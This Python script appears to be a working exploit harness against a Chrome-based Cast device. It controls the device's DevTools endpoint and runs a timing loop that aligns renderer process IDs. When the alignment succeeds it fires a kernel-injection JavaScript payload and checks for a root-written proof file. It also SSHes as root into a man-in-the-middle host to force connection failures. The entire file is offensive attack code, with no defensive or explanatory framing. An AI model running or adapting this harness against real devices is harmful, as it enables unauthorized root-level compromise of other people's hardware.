#!/usr/bin/env python3
"""Definitive alignment loop.

G is attributed by cpuTime delta (robust to renderer reuse). Coarse phase uses
STOP+LAUNCH; fine phase uses single navigations (one renderer creation each) to walk
gap down to exactly 0. On gap==0, fires the kernel-injection payload."""
import subprocess, re, json, time, sys, os
IP='192.168.9.96'
RECV='https://cast.001060.xyz/receiver.html'
FILE='file:///data/chrome/'
FINAL='/tmp/exploit_execveat_final.js'
LOG='/tmp/fire8.log'
def run(cmd,t=40):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def say(*a):
    s=' '.join(str(x) for x in a)
    print(s,flush=True)
    with open(LOG,'a') as f: f.write(s+'\n')
def cdp_ok(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs(n=5):
    for _ in range(n):
        out=run("timeout 12 node /tmp/getprocessinfo.mjs",13)
        try:
            j=json.loads(out.strip().splitlines()[-1])
            if j: return j
        except Exception: pass
        time.sleep(0.2)
    return None
def burn(ms=1200):
    run('timeout 25 node /tmp/cdp_eval.mjs "(function(){var t=Date.now(),s=0;while(Date.now()-t<%d){s+=Math.sqrt(s+1)}return s})()"'%ms,26)
def innerP(n=14):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))>>16
        time.sleep(0.15)
    return None
def measure():
    s1=procs()
    if not s1: return None
    burn(); P=innerP(); s2=procs()
    if not s2 or P is None: return None
    best=None;bd=0
    for a in s2:
        if a['type']!='renderer': continue
        o=[x for x in s1 if x['id']==a['id']]
        d=a['cpuTime']-(o[0]['cpuTime'] if o else 0)
        if d>bd: bd=d;best=a['id']
    if best is None or bd<0.25: return None
    return {'P':P,'G':best,'gap':(P-best)%4096}
def nav(u): return run("timeout 20 node /tmp/lstmp.mjs '%s' >/dev/null 2>&1"%u,21)
def relaunch():
    run('timeout 30 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',32)
    for _ in range(20):
        time.sleep(0.6)
        if cdp_ok(): return True
    return False
def recover():
    say('  [recover]')
    run('ssh -o BatchMode=yes -o ConnectTimeout=8 root@192.168.9.72 \'L=/home/tkiethuynh/mitm/mitm.log; n0=$(grep -c FAIL_CONN $L); touch /home/tkiethuynh/mitm/fail_conn; for i in $(seq 1 20); do sleep 2; n=$(grep -c FAIL_CONN $L); [ $((n-n0)) -ge 4 ] && break; done; sleep 2; rm -f /home/tkiethuynh/mitm/fail_conn\' >/dev/null 2>&1',80)
    return relaunch()
def proof():
    out=run("timeout 18 node /tmp/list_dir2.mjs 'file:///data/' 1300 noback",19)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return [n for n in d['names'] if n=='root_id']
    except Exception: return None
def fire():
    return run('timeout 25 node /tmp/cdp_eval.mjs "$(cat %s)"'%FINAL,26).strip()[-220:]
if __name__=='__main__':
    budget=float(sys.argv[1]) if len(sys.argv)>1 else 14400
    end=time.time()+budget
    if not cdp_ok() and not recover(): say('no cdp'); sys.exit(1)
    nav(RECV)
    cyc=0; best=9999
    while time.time()<end:
        if not cdp_ok():
            if not recover(): say('lost'); sys.exit(1)
            nav(RECV)
        m=measure()
        if not m:
            nav(RECV); continue
        cyc+=1
        gap=m['gap']
        if gap<best: best=gap
        if gap>60:
            if not relaunch(): recover()
        else:
            nav(FILE)
        if gap<=30 or cyc%40==0:
            say('c%-5d P=%d G=%d gap=%d best=%d'%(cyc,m['P'],m['G'],gap,best))
        if gap==0:
            say('*** gap=0 -> FIRE ***')
            out=fire(); say('fire:',out)
            time.sleep(6)
            if not cdp_ok(): recover()
            p=proof(); say('proof /data/root_id:',p)
            json.dump({'P':m['P'],'G':m['G'],'fire':out,'proof':p},open('/tmp/hit.json','w'))
            sys.exit(0 if p else 3)
        nav(RECV)
    say('budget done cyc=%d best=%d'%(cyc,best))
